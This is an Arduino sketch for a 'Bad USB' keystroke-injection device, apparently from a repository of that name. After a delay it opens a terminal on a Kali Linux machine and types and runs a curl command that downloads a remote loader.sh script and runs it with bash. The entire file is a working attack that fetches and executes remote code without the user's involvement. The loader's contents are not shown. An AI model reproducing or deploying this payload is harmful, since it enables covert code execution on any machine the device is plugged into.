#include <Keyboard.h>

void setup() {
  // 1. Wait for 3 minutes (180,000 ms) to give you time to connect to Kali
  delay(180000); 

  // 2. Open terminal in Kali Linux (Ctrl + Alt + T)
  Keyboard.press(KEY_LEFT_CTRL);
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press('t');
  Keyboard.releaseAll();
  
  // 3. Wait for 3 seconds to let the terminal open
  delay(3000);

  // 4. Type the command to download and execute the loader script
  // ⚠️ Username is correct now (malllaaakkkk)
  Keyboard.print("curl -sL https://raw.githubusercontent.com/malllaaakkkk/Bad-USB/main/loader.sh -o /tmp/loader.sh && bash /tmp/loader.sh");
  
  // 5. Press Enter
  delay(500);
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
}

void loop() {
  // Do nothing
}